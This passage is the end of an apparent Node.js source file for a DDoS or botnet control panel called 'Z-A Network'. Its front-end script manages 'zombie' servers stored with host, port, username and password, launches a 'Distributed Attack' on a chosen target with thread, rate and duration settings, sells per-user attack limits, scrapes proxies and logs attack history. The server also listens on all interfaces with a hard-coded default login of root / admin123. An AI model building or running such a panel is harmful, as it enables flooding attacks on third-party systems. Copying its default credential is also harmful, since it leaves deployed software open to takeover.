  <div id="modal-user" class="hidden fixed inset-0 bg-black/80 backdrop-blur-md items-center justify-center z-[1000]">
    <div class="glass-strong rounded-2xl p-8 w-full max-w-md glow-border">
      <h3 class="text-xl font-bold mb-6">Create User</h3>
      <input type="text" id="usr-name" placeholder="Username" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-3 text-white outline-none focus:border-indigo-500">
      <input type="password" id="usr-pass" placeholder="Password" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-3 text-white outline-none focus:border-indigo-500">
      <select id="usr-role" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-3 text-white outline-none focus:border-indigo-500"><option value="user">User</option><option value="admin">Admin</option></select>
      <input type="number" id="usr-maxdur" value="120" placeholder="Max Duration (s)" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-3 text-white outline-none focus:border-indigo-500">
      <input type="number" id="usr-maxzombie" value="1" placeholder="Max Zombies" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-6 text-white outline-none focus:border-indigo-500">
      <div class="flex gap-3">
        <button onclick="addUser()" class="flex-1 bg-indigo-600 hover:bg-indigo-500 text-white font-semibold py-3 rounded-xl transition">Create</button>
        <button onclick="document.getElementById('modal-user').classList.remove('!flex')" class="flex-1 bg-red-600 hover:bg-red-500 text-white font-semibold py-3 rounded-xl transition">Cancel</button>
      </div>
    </div>
  </div>

  <div id="modal-proxy" class="hidden fixed inset-0 bg-black/80 backdrop-blur-md items-center justify-center z-[1000]">
    <div class="glass-strong rounded-2xl p-8 w-full max-w-md glow-border">
      <h3 class="text-xl font-bold mb-6">Add Proxy</h3>
      <input type="text" id="proxy-input" placeholder="IP:PORT" class="w-full bg-black/40 border border-white/10 rounded-xl px-4 py-3 mb-6 text-white outline-none focus:border-indigo-500">
      <div class="flex gap-3">
        <button onclick="addProxy()" class="flex-1 bg-indigo-600 hover:bg-indigo-500 text-white font-semibold py-3 rounded-xl transition">Save</button>
        <button onclick="document.getElementById('modal-proxy').classList.remove('!flex')" class="flex-1 bg-red-600 hover:bg-red-500 text-white font-semibold py-3 rounded-xl transition">Cancel</button>
      </div>
    </div>
  </div>

  <script>
    let currentUser = null;

    async function login() {
      const res = await fetch('/api/login', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({username: document.getElementById('login-user').value, password: document.getElementById('login-pass').value}) });
      if (res.ok) { currentUser = (await res.json()).user; initApp(); }
      else { const e = document.getElementById('login-err'); e.innerText = 'Invalid credentials'; e.classList.remove('hidden'); }
    }

    async function logout() { await fetch('/api/logout'); window.location.reload(); }

    async function initApp() {
      document.getElementById('login-screen').classList.add('hidden');
      document.getElementById('app').classList.remove('hidden');
      document.getElementById('app').classList.add('flex');
      document.getElementById('top-username').innerText = currentUser.username;
      document.getElementById('top-role').innerText = currentUser.role;
      if (currentUser.role === 'owner' || currentUser.role === 'admin') document.querySelectorAll('.admin-only').forEach(e => e.classList.remove('hidden'));
      document.getElementById('lim-dur').innerText = currentUser.maxDuration === 0 ? 'Unlimited' : currentUser.maxDuration + 's';
      document.getElementById('lim-zombie').innerText = currentUser.maxZombies === 0 ? 'Unlimited' : currentUser.maxZombies;
      loadDashboard();
    }

    function nav(page, el) {
      document.querySelectorAll('.content').forEach(c => c.classList.add('hidden'));
      document.querySelectorAll('.nav-item').forEach(n => n.classList.remove('active', 'bg-indigo-500/10', 'text-indigo-400'));
      document.getElementById('page-' + page).classList.remove('hidden');
      if(el) { el.classList.add('active', 'bg-indigo-500/10', 'text-indigo-400'); }
      if(page === 'servers') loadServers();
      if(page === 'users') loadUsers();
      if(page === 'history') loadHistory();
      if(page === 'proxies') loadProxies();
    }

    async function loadDashboard() {
      const res = await fetch('/api/stats');
      const data = await res.json();
      document.getElementById('s-total').innerText = data.totalZombies;
      document.getElementById('s-online').innerText = data.onlineZombies;
      document.getElementById('s-busy').innerText = data.busyZombies;
      document.getElementById('s-free').innerText = data.freeZombies;
      document.getElementById('zombie-avail').innerText = data.freeZombies + ' free';
      document.getElementById('s-proxies').innerText = data.totalProxies;
      document.getElementById('proxy-updated').innerText = data.lastProxyUpdate ? new Date(data.lastProxyUpdate).toLocaleString() : 'Never';
    }

    async function startAttack() {
      const btn = event.target;
      const resDiv = document.getElementById('atk-result');
      const payload = { method: document.getElementById('atk-method').value, target: document.getElementById('atk-target').value, threads: document.getElementById('atk-threads').value, rate: document.getElementById('atk-rate').value, duration: document.getElementById('atk-duration').value, zombieCount: document.getElementById('atk-zombies').value };
      btn.innerText = 'Launching...'; btn.disabled = true;
      resDiv.innerHTML = '<span class="text-indigo-400">Connecting to zombie network...</span>';
      const res = await fetch('/api/attack', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(payload) });
      const data = await res.json();
      if (res.ok) {
        let html = '<span class="text-emerald-400">' + data.message + '</span>';
        if (data.details.failed.length > 0) html += '<br><span class="text-red-400 text-xs">Failed: ' + data.details.failed.map(f => f.server + ' (' + f.error + ')').join(', ') + '</span>';
        resDiv.innerHTML = html; loadDashboard();
      } else resDiv.innerHTML = '<span class="text-red-400">' + data.error + '</span>';
      btn.innerText = '🚀 Launch Distributed Attack'; btn.disabled = false;
    }

    async function loadServers() {
      const res = await fetch('/api/servers');
      const data = await res.json();
      document.getElementById('servers-table').innerHTML = data.map(s => {
        const statusBadge = s.status === 'offline' ? '<span class="text-xs font-bold uppercase bg-red-500/15 text-red-400 px-3 py-1 rounded-full">Offline</span>' : '<span class="text-xs font-bold uppercase bg-emerald-500/15 text-emerald-400 px-3 py-1 rounded-full">Online</span>';
        const usageBadge = s.busy ? '<span class="text-xs font-bold uppercase bg-amber-500/15 text-amber-400 px-3 py-1 rounded-full">Attacking</span>' : '<span class="text-xs font-bold uppercase bg-emerald-500/15 text-emerald-400 px-3 py-1 rounded-full">Free</span>';
        return '<tr class="border-b border-white/5"><td class="px-6 py-4 font-medium">' + s.name + '</td><td class="px-6 py-4"><code class="text-sm">' + s.host + '</code></td><td class="px-6 py-4">' + s.port + '</td><td class="px-6 py-4">' + statusBadge + '</td><td class="px-6 py-4">' + usageBadge + '</td><td class="px-6 py-4"><button onclick="delServer(\'' + s.id + '\')" class="bg-red-600 hover:bg-red-500 text-white text-xs font-semibold px-3 py-1.5 rounded-lg transition">Delete</button></td></tr>';
      }).join('');
    }

    async function addServer() {
      const payload = { name: document.getElementById('srv-name').value, host: document.getElementById('srv-host').value, port: document.getElementById('srv-port').value, username: document.getElementById('srv-user').value, password: document.getElementById('srv-pass').value };
      await fetch('/api/servers', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(payload) });
      document.getElementById('modal-server').classList.remove('!flex'); loadServers();
    }

    async function delServer(id) { if(!confirm('Delete this zombie?')) return; await fetch('/api/servers/' + id, { method: 'DELETE' }); loadServers(); }

    async function loadUsers() {
      const res = await fetch('/api/users'); const data = await res.json();
      document.getElementById('users-table').innerHTML = data.map(u => '<tr class="border-b border-white/5"><td class="px-6 py-4 font-medium">' + u.username + '</td><td class="px-6 py-4 capitalize">' + u.role + '</td><td class="px-6 py-4">' + (u.maxDuration === 0 ? 'Unlimited' : u.maxDuration + 's') + '</td><td class="px-6 py-4">' + (u.maxZombies === 0 ? 'Unlimited' : u.maxZombies) + '</td><td class="px-6 py-4">' + (u.username !== 'root' ? '<button onclick="delUser(\'' + u.username + '\')" class="bg-red-600 hover:bg-red-500 text-white text-xs font-semibold px-3 py-1.5 rounded-lg transition">Delete</button>' : '<span class="text-slate-500 text-xs">Protected</span>') + '</td></tr>').join('');
    }

    async function addUser() {
      const payload = { username: document.getElementById('usr-name').value, password: document.getElementById('usr-pass').value, role: document.getElementById('usr-role').value, maxDuration: document.getElementById('usr-maxdur').value, maxZombies: document.getElementById('usr-maxzombie').value };
      const res = await fetch('/api/users', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify(payload) });
      const data = await res.json();
      if(res.ok) { document.getElementById('modal-user').classList.remove('!flex'); loadUsers(); } else alert(data.error);
    }

    async function delUser(username) { if(!confirm('Delete user?')) return; await fetch('/api/users/' + username, { method: 'DELETE' }); loadUsers(); }

    async function loadHistory() {
      const res = await fetch('/api/stats'); const data = await res.json();
      document.getElementById('history-table').innerHTML = data.history.map(h => '<tr class="border-b border-white/5"><td class="px-6 py-4 font-medium">' + h.user + '</td><td class="px-6 py-4">' + h.method + '</td><td class="px-6 py-4"><code class="text-sm">' + h.target + '</code></td><td class="px-6 py-4">' + h.zombies + '</td><td class="px-6 py-4 text-slate-400">' + new Date(h.time).toLocaleString() + '</td></tr>').join('') || '<tr><td colspan="5" class="px-6 py-12 text-center text-slate-500">No history yet</td></tr>';
    }

    async function loadProxies() {
      const res = await fetch('/api/proxies'); const data = await res.json();
      document.getElementById('proxy-count').innerText = data.count;
      document.getElementById('proxy-last-update').innerText = data.lastUpdated ? new Date(data.lastUpdated).toLocaleString() : 'Never';
      document.getElementById('proxy-table').innerHTML = data.list.map(p => '<tr class="border-b border-white/5"><td class="px-6 py-3 font-mono text-sm">' + p + '</td><td class="px-6 py-3"><button onclick="delProxy(\'' + encodeURIComponent(p) + '\')" class="bg-red-600 hover:bg-red-500 text-white text-xs font-semibold px-3 py-1.5 rounded-lg transition">Remove</button></td></tr>').join('') || '<tr><td colspan="2" class="px-6 py-12 text-center text-slate-500">No proxies yet. Click Scrape Live Proxies.</td></tr>';
    }

    async function scrapeProxies() {
      const btn = event.target;
      btn.innerText = 'Scraping...'; btn.disabled = true;
      const res = await fetch('/api/proxies/scrape', { method: 'POST' });
      const data = await res.json();
      if (data.success) { alert('Scraped ' + data.count + ' proxies!'); loadProxies(); }
      else alert('Failed: ' + data.error);
      btn.innerText = '🌐 Scrape Live Proxies'; btn.disabled = false;
    }

    async function addProxy() {
      const proxy = document.getElementById('proxy-input').value.trim();
      if(!proxy) return;
      const res = await fetch('/api/proxies/add', { method: 'POST', headers: {'Content-Type': 'application/json'}, body: JSON.stringify({proxy}) });
      const data = await res.json();
      if(res.ok) { document.getElementById('modal-proxy').classList.remove('!flex'); document.getElementById('proxy-input').value = ''; loadProxies(); }
      else alert(data.error);
    }

    async function delProxy(proxy) {
      if(!confirm('Remove this proxy?')) return;
      await fetch('/api/proxies/' + proxy, { method: 'DELETE' });
      loadProxies();
    }

    fetch('/api/me').then(r => { if(r.ok) r.json().then(u => { currentUser = u; initApp(); }); });
    setInterval(() => { if (document.getElementById('app').classList.contains('flex')) loadDashboard(); }, 10000);
  </script>
</body>
</html>
  `);
});

app.listen(CONFIG.PORT, '0.0.0.0', () => {
  console.log(`[Z-A Network] Panel running on http://0.0.0.0:${CONFIG.PORT}`);
  console.log(`[Z-A Network] Default Login: root / admin123`);
});